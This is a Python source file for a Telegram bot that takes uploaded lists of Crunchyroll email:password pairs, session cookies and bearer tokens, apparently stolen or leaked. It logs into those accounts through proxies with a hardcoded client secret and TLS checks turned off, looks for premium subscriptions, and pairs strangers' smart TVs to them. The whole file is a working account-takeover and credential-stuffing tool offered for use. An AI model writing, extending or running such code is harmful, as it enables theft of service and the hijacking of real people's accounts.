import asyncio
import io
import json
import os
import random
import re
import string
import sys
import threading
import uuid
import zipfile
from datetime import datetime

import requests
from urllib3.exceptions import InsecureRequestWarning
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
from telegram.constants import ParseMode

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# ==========================================
# CONFIG (Environment Variables + Defaults)
# ==========================================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_IDS = [
    int(x.strip())
    for x in os.environ.get("ADMIN_IDS", "6177293322").split(",")
    if x.strip().lstrip("-").isdigit()
]

VAULT_DIR = os.environ.get("VAULT_DIR", "cr_vault").strip() or "cr_vault"
PROXY_FILE = os.environ.get("PROXY_FILE", "proxy.txt").strip() or "proxy.txt"
REQUEST_TIMEOUT = 15

CR_API_HOST = "https://beta-api.crunchyroll.com"
CR_WEB_HOST = "https://www.crunchyroll.com"
CR_CLIENT_ID = "rjs0ltx0dbwkliwxdzdf"
CR_CLIENT_SECRET = "4V7rf21-UFXeZ-5XAd0X_QPwr1gu_i1s"

APP_UA = "Crunchyroll/ANDROIDTV/3.65.0_22347 (Android 10; en-US; sdk_google_atv_x86)"
WEB_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"
)

PLAN_BY_STREAMS = {"1": "Fan", "4": "Mega Fan", "6": "Ultimate Fan"}

vault_lock = threading.Lock()
stats_lock = threading.Lock()

stats = {
    "total_logins": 0,
    "successful": 0,
    "failed": 0,
    "codes_rejected": 0,
    "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
}


# ==========================================
# OPTIONAL PROXY LOADER (Manual only — no scraping)
# ==========================================
def parse_proxy_line(line: str):
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    line = re.sub(r"^([a-zA-Z][a-zA-Z0-9+.-]*):/+", r"\1://", line)
    m = re.match(
        r"^(?P<scheme>https?|socks5h?|socks4a?)://"
        r"(?:(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@)?"
        r"(?P<host>\[[^\]]+\]|[^:\s]+):(?P<port>\d+)$",
        line,
        re.IGNORECASE,
    )
    if m:
        d = m.groupdict()
        host = d["host"].strip("[]")
        url = (
            f"{d['scheme']}://{d['user']}:{d['password']}@{host}:{d['port']}"
            if d.get("user")
            else f"{d['scheme']}://{host}:{d['port']}"
        )
        return {"http": url, "https": url}
    m = re.match(r"^(?P<user>[^:@\s]+):(?P<password>[^@\s]+)@(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict()
        url = f"http://{d['user']}:{d['password']}@{d['host']}:{d['port']}"
        return {"http": url, "https": url}
    m = re.match(r"^(?P<host>[^:\s]+):(?P<port>\d+)$", line)
    if m:
        d = m.groupdict()
        url = f"http://{d['host']}:{d['port']}"
        return {"http": url, "https": url}
    parts = line.split(":")
    if len(parts) == 4:
        a, b, c, d = parts
        if b.isdigit() and not d.isdigit():
            url = f"http://{c}:{d}@{a}:{b}"
            return {"http": url, "https": url}
        if d.isdigit() and not b.isdigit():
            url = f"http://{a}:{b}@{c}:{d}"
            return {"http": url, "https": url}
    return None


def load_proxies():
    proxies = []
    env_p = os.environ.get("PROXY_LIST", "").strip()
    if env_p:
        for line in re.split(r"[\r\n,|]+", env_p):
            p = parse_proxy_line(line)
            if p:
                proxies.append(p)
        if proxies:
            return proxies
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                p = parse_proxy_line(line)
                if p:
                    proxies.append(p)
    return proxies


proxies_list = load_proxies()


# ==========================================
# ACCOUNT / COOKIE PARSER (email:pass, etp_rt, or Bearer token)
# ==========================================
EMAIL_PASS_RE = re.compile(r"([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}):([^\s\"'<>,]{3,128})")
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{5,}")
ETP_RT_RE = re.compile(r"etp_rt[\"'\s:=]+([A-Za-z0-9+/=._\-]{16,})", re.I)


def extract_cr_accounts(content: str) -> list:
    """Extracts email:pass, etp_rt cookie, or JWT tokens from any text/json/netscape file."""
    if not content:
        return []
    found = []
    seen = set()

    # 1. Netscape cookie line (etp_rt)
    for line in content.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip().lower() == "etp_rt":
            val = parts[6].strip()
            if val and ("cookie", val) not in seen:
                seen.add(("cookie", val))
                found.append({"type": "cookie", "value": val})

    # 2. JSON cookie array
    s = content.strip()
    if s.startswith("[") or s.startswith("{"):
        try:
            data = json.loads(s)
            items = data if isinstance(data, list) else (data.get("cookies") or [data])
            if isinstance(items, list):
                for item in items:
                    if isinstance(item, dict) and str(item.get("name", "")).lower() == "etp_rt":
                        val = str(item.get("value", "")).strip()
                        if val and ("cookie", val) not in seen:
                            seen.add(("cookie", val))
                            found.append({"type": "cookie", "value": val})
        except Exception:
            pass

    # 3. email:pass lines
    for m in EMAIL_PASS_RE.finditer(content):
        email, pw = m.group(1), m.group(2)
        key = ("email", email.lower())
        if key not in seen:
            seen.add(key)
            found.append({"type": "email", "value": email, "password": pw})

    # 4. Raw etp_rt=...
    for m in ETP_RT_RE.finditer(content):
        val = m.group(1).strip()
        if ("cookie", val) not in seen:
            seen.add(("cookie", val))
            found.append({"type": "cookie", "value": val})

    # 5. Raw JWT access token
    for m in JWT_RE.finditer(content):
        val = m.group(0)
        if ("token", val) not in seen:
            seen.add(("token", val))
            found.append({"type": "token", "value": val})

    return found


# ==========================================
# CRUNCHYROLL AUTH & TV ACTIVATION
# ==========================================
def get_bearer_token(cred: dict, proxy: dict = None) -> dict:
    ctype = cred.get("type")
    if ctype == "token":
        return {"ok": True, "token": cred.get("value", "")}

    if ctype == "email":
        try:
            r = requests.post(
                f"{CR_API_HOST}/auth/v1/token",
                data={
                    "grant_type": "password",
                    "username": cred.get("value", ""),
                    "password": cred.get("password", ""),
                    "scope": "offline_access",
                    "client_id": CR_CLIENT_ID,
                    "client_secret": CR_CLIENT_SECRET,
                    "device_type": "Google SDK built for x86",
                    "device_id": str(uuid.uuid4()),
                    "device_name": "sdk_google_atv_x86",
                },
                headers={
                    "User-Agent": APP_UA,
                    "Accept": "application/json",
                    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "ETP-Anonymous-ID": str(uuid.uuid4()),
                },
                proxies=proxy,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if r.status_code == 200:
                tok = r.json().get("access_token")
                if tok:
                    return {"ok": True, "token": tok}
            return {"ok": False, "error": f"Login failed (HTTP {r.status_code})"}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    if ctype == "cookie":
        try:
            r = requests.post(
                f"{CR_API_HOST}/auth/v1/token",
                data={
                    "grant_type": "etp_rt_cookie",
                    "device_id": str(uuid.uuid4()),
                    "device_type": "Firefox on Windows",
                },
                headers={
                    "User-Agent": WEB_UA,
                    "Accept": "application/json",
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Origin": CR_WEB_HOST,
                    "Referer": f"{CR_WEB_HOST}/",
                },
                cookies={"etp_rt": cred.get("value", "")},
                proxies=proxy,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if r.status_code == 200:
                tok = r.json().get("access_token")
                if tok:
                    return {"ok": True, "token": tok}
            return {"ok": False, "error": f"Cookie expired (HTTP {r.status_code})"}
        except Exception as e:
            return {"ok": False, "error": str(e)}

    return {"ok": False, "error": "Unsupported account format"}


def fetch_cr_subscription(bearer: str, proxy: dict = None) -> dict:
    info = {"subscribed": False, "plan": "Free", "country": "Unknown", "expiry": "N/A"}
    hdrs = {"Authorization": f"Bearer {bearer}", "User-Agent": WEB_UA, "Accept": "application/json"}
    try:
        me_r = requests.get(f"{CR_API_HOST}/accounts/v1/me", headers=hdrs, proxies=proxy, timeout=REQUEST_TIMEOUT, verify=False)
        if me_r.status_code != 200:
            return info
        me = me_r.json()
        ext_id = me.get("external_id", "")
        acc_id = me.get("account_id", "")
        if not ext_id:
            return info

        ben_r = requests.get(
            f"{CR_API_HOST}/subs/v1/subscriptions/{ext_id}/benefits",
            headers=hdrs,
            proxies=proxy,
            timeout=REQUEST_TIMEOUT,
            verify=False,
        )
        if ben_r.status_code == 200 and "concurrent_streams" in ben_r.text:
            info["subscribed"] = True
            m_st = re.search(r'"concurrent_streams\.(\d+)"', ben_r.text)
            if m_st:
                info["plan"] = PLAN_BY_STREAMS.get(m_st.group(1), f"Premium ({m_st.group(1)} Streams)")
            else:
                info["plan"] = "Premium"
            m_cc = re.search(r'"subscription_country"\s*:\s*"([^"]+)"', ben_r.text)
            if m_cc:
                info["country"] = m_cc.group(1).upper()

        if acc_id and info["subscribed"]:
            s3_r = requests.get(
                f"{CR_API_HOST}/subs/v3/subscriptions/{acc_id}",
                headers=hdrs,
                proxies=proxy,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if s3_r.status_code == 200:
                m_exp = re.search(r'"expiration_date"\s*:\s*"([^T"]+)', s3_r.text)
                if m_exp:
                    info["expiry"] = m_exp.group(1)
    except Exception:
        pass
    return info


def pair_crunchyroll_tv(bearer: str, tv_code: str, proxy: dict = None) -> dict:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6:
        return {"success": False, "error": "Invalid TV code! Enter 6 alphanumeric characters."}

    hdrs = {
        "Authorization": f"Bearer {bearer}",
        "User-Agent": WEB_UA,
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
        "Origin": CR_WEB_HOST,
        "Referer": f"{CR_WEB_HOST}/activate",
    }
    last_err = "TV activation failed"
    for base in (CR_WEB_HOST, CR_API_HOST):
        try:
            r = requests.post(
                f"{base}/auth/v1/device",
                json={"user_code": code},
                headers=hdrs,
                proxies=proxy,
                timeout=REQUEST_TIMEOUT,
                verify=False,
            )
            if r.status_code in (200, 201, 204):
                return {"success": True, "device": "Smart TV"}
            try:
                j = r.json()
                err_msg = j.get("code") or j.get("error") or j.get("message") or f"HTTP {r.status_code}"
            except Exception:
                err_msg = f"HTTP {r.status_code}"
            last_err = str(err_msg)
            if any(k in last_err.lower() for k in ("invalid", "expired", "not_found", "user_code")):
                return {"success": False, "error": "Invalid or expired TV code"}
        except Exception as e:
            last_err = str(e)
    return {"success": False, "error": last_err}


# ==========================================
# VAULT HELPERS (Same as PrimeVideoTV.py)
# ==========================================
def get_vault_files():
    if not os.path.exists(VAULT_DIR):
        return []
    return [f for f in os.listdir(VAULT_DIR) if f.lower().endswith(".json")]


def count_vault_accounts():
    return len(get_vault_files())


def pop_random_vault_account():
    with vault_lock:
        files = get_vault_files()
        if not files:
            return None, None
        filename = random.choice(files)
        filepath = os.path.join(VAULT_DIR, filename)
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                data = json.load(f)
            os.remove(filepath)
            return filename, data
        except Exception:
            return None, None


def process_cr_tv_login(tv_code: str) -> dict:
    max_attempts = min(30, max(count_vault_accounts(), 1))
    attempts = 0

    while attempts < max_attempts:
        attempts += 1
        filename, cred = pop_random_vault_account()
        if not filename or not cred:
            return {"success": False, "error": "no_accounts"}

        proxy = random.choice(proxies_list) if proxies_list else None
        auth = get_bearer_token(cred, proxy)
        if not auth.get("ok"):
            continue

        bearer = auth["token"]
        sub = fetch_cr_subscription(bearer, proxy)
        if not sub.get("subscribed"):
            continue

        res = pair_crunchyroll_tv(bearer, tv_code, proxy)
        res["plan"] = sub.get("plan", "Premium")
        res["country"] = sub.get("country", "Unknown")
        res["expiry"] = sub.get("expiry", "N/A")
        return res

    return {"success": False, "error": "all_dead"}


# ==========================================
# TELEGRAM HANDLERS
# ==========================================
BRAILLE_FRAMES = ["⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏"]


async def animate_message(context: ContextTypes.DEFAULT_TYPE, chat_id: int, message_id: int, stop_event: asyncio.Event):
    idx = 0
    while not stop_event.is_set():
        frame = BRAILLE_FRAMES[idx % len(BRAILLE_FRAMES)]
        try:
            await context.bot.edit_message_text(
                chat_id=chat_id,
                message_id=message_id,
                text=f"{frame} Pairing Crunchyroll TV...\n\nPlease wait...",
            )
        except Exception:
            pass
        idx += 1
        await asyncio.sleep(0.4)


async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    vault_count = count_vault_accounts()
    await update.message.reply_text(
        f"👋 <b>Hey {user.first_name}!</b>\n\n"
        f"🍥 <b>Crunchyroll TV Login Bot</b>\n\n"
        f"📺 Use <code>/tv ABCD12</code> to pair your Smart TV\n"
        f"🗄️ Accounts in vault: <b>{vault_count}</b>\n\n"
        f"<i>Send your 6-character TV code and I'll activate it!</i>",
        parse_mode=ParseMode.HTML,
        reply_to_message_id=update.message.message_id,
    )


async def tv_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    message_id = update.message.message_id

    args = context.args
    if not args:
        await update.message.reply_text(
            "❌ <b>Usage:</b> <code>/tv ABCD12</code>",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message_id,
        )
        return

    tv_code = re.sub(r"[^A-Za-z0-9]", "", args[0]).upper()
    if len(tv_code) != 6:
        await update.message.reply_text(
            "❌ TV code must be exactly <b>6 alphanumeric characters</b>",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message_id,
        )
        return

    if count_vault_accounts() == 0:
        await update.message.reply_text(
            "😔 <b>No accounts left in vault!</b>\n\nWait for admin to upload more.",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message_id,
        )
        return

    status_msg = await update.message.reply_text(
        f"🔍 <b>Starting Crunchyroll TV pairing...</b>\n\n"
        f"📺 Code: <code>{tv_code}</code>\n"
        f"🗄️ Searching vault for a working Premium account...",
        parse_mode=ParseMode.HTML,
        reply_to_message_id=message_id,
    )

    stop_anim = asyncio.Event()
    asyncio.create_task(animate_message(context, chat_id, status_msg.message_id, stop_anim))

    result = await asyncio.to_thread(process_cr_tv_login, tv_code)

    stop_anim.set()
    await asyncio.sleep(0.45)

    if result.get("success"):
        with stats_lock:
            stats["total_logins"] += 1
            stats["successful"] += 1
        response = (
            f"✅ <b>CRUNCHYROLL TV PAIRED!</b>\n\n"
            f"📺 Code: <code>{tv_code}</code>\n"
            f"📦 Plan: <b>{result.get('plan', 'Premium')}</b>\n"
            f"🌍 Country: <b>{result.get('country', 'N/A')}</b>\n"
            f"📅 Expiry: <b>{result.get('expiry', 'N/A')}</b>\n\n"
            f"<i>Your TV is now ready to watch Crunchyroll!</i> 🍿"
        )
    elif result.get("error") == "no_accounts":
        with stats_lock:
            stats["total_logins"] += 1
            stats["failed"] += 1
        response = "😔 <b>All accounts exhausted!</b>\n\nNo working accounts left in vault."
    elif result.get("error") == "all_dead":
        with stats_lock:
            stats["total_logins"] += 1
            stats["failed"] += 1
        response = "❌ <b>No working Premium accounts found!</b>\n\nVault is now empty."
    elif "Invalid or expired TV code" in str(result.get("error", "")):
        with stats_lock:
            stats["total_logins"] += 1
            stats["codes_rejected"] += 1
        response = (
            f"❌ <b>Invalid or Expired TV Code</b>\n\n"
            f"📺 Code: <code>{tv_code}</code>\n"
            f"<i>Please check your TV screen and try again with a fresh code.</i>"
        )
    else:
        with stats_lock:
            stats["total_logins"] += 1
            stats["codes_rejected"] += 1
        response = (
            f"❌ <b>Pairing Failed</b>\n\n"
            f"📺 Code: <code>{tv_code}</code>\n"
            f"⚠️ Error: {result.get('error', 'Unknown')}"
        )

    await status_msg.edit_text(response, parse_mode=ParseMode.HTML)


async def upload_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    message_id = update.message.message_id

    if user_id not in ADMIN_IDS:
        await update.message.reply_text("🚫 <b>Admin only!</b>", parse_mode=ParseMode.HTML, reply_to_message_id=message_id)
        return

    doc = update.message.document or (update.message.reply_to_message.document if update.message.reply_to_message else None)
    if not doc:
        await update.message.reply_text(
            "📎 <b>Usage:</b> Reply to a <code>.zip</code>, <code>.txt</code>, or <code>.json</code> file with <code>/upload</code>\n\n"
            "Supports <code>email:pass</code>, <code>etp_rt</code> cookies, or Bearer tokens.",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message_id,
        )
        return

    fname = (doc.file_name or "").lower()
    if not fname.endswith((".zip", ".txt", ".json", ".csv")):
        await update.message.reply_text(
            "❌ Only <b>.zip, .txt, .json, .csv</b> files are accepted!",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message_id,
        )
        return

    status_msg = await update.message.reply_text("📥 <b>Downloading...</b>", parse_mode=ParseMode.HTML, reply_to_message_id=message_id)

    try:
        tg_file = await context.bot.get_file(doc.file_id)
        raw_bytes = await tg_file.download_as_bytearray()
        await status_msg.edit_text("📂 <b>Extracting accounts...</b>", parse_mode=ParseMode.HTML)

        os.makedirs(VAULT_DIR, exist_ok=True)
        extracted = []

        if fname.endswith(".zip"):
            with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
                for name in zf.namelist():
                    if name.endswith("/") or name.startswith("__MACOSX") or os.path.basename(name).startswith("."):
                        continue
                    if not name.lower().endswith((".txt", ".json", ".csv")):
                        continue
                    content = zf.read(name).decode("utf-8", errors="ignore")
                    extracted.extend(extract_cr_accounts(content))
        else:
            content = bytes(raw_bytes).decode("utf-8", errors="ignore")
            extracted.extend(extract_cr_accounts(content))

        added = 0
        with vault_lock:
            for item in extracted:
                rand_id = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
                dest = os.path.join(VAULT_DIR, f"cr_{rand_id}.json")
                with open(dest, "w", encoding="utf-8") as f:
                    json.dump(item, f)
                added += 1

        vault_count = count_vault_accounts()
        await status_msg.edit_text(
            f"✅ <b>Upload complete!</b>\n\n"
            f"📥 Added: <b>{added}</b> accounts\n"
            f"🗄️ Total in vault: <b>{vault_count}</b>",
            parse_mode=ParseMode.HTML,
        )
    except Exception as e:
        await status_msg.edit_text(f"❌ <b>Error:</b> {str(e)}", parse_mode=ParseMode.HTML)


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    message_id = update.message.message_id

    if user_id not in ADMIN_IDS:
        await update.message.reply_text("🚫 <b>Admin only!</b>", parse_mode=ParseMode.HTML, reply_to_message_id=message_id)
        return

    vault_count = count_vault_accounts()
    with stats_lock:
        msg = (
            f"📊 <b>Crunchyroll Bot Statistics</b>\n\n"
            f"🗄️ <b>Accounts in vault:</b> {vault_count}\n"
            f"📺 <b>Total logins attempted:</b> {stats['total_logins']}\n"
            f"✅ <b>Successful:</b> {stats['successful']}\n"
            f"❌ <b>Failed (dead/free):</b> {stats['failed']}\n"
            f"🚫 <b>Codes rejected:</b> {stats['codes_rejected']}\n"
            f"⏰ <b>Bot started:</b> {stats['started_at']}\n"
        )
    await update.message.reply_text(msg, parse_mode=ParseMode.HTML, reply_to_message_id=message_id)


def main():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN environment variable is missing!")

    os.makedirs(VAULT_DIR, exist_ok=True)
    print("=" * 50)
    print("  Crunchyroll TV Login Bot (Lightweight)")
    print("=" * 50)
    print(f"[*] Accounts in vault: {count_vault_accounts()}")
    print(f"[*] Proxies loaded: {len(proxies_list)}")
    print(f"[*] Admin IDs: {ADMIN_IDS}")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("tv", tv_command))
    app.add_handler(CommandHandler("upload", upload_command))
    app.add_handler(CommandHandler("stats", stats_command))

    print("[*] Bot started! Press Ctrl+C to stop.")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Stopped.")
        sys.exit(0)
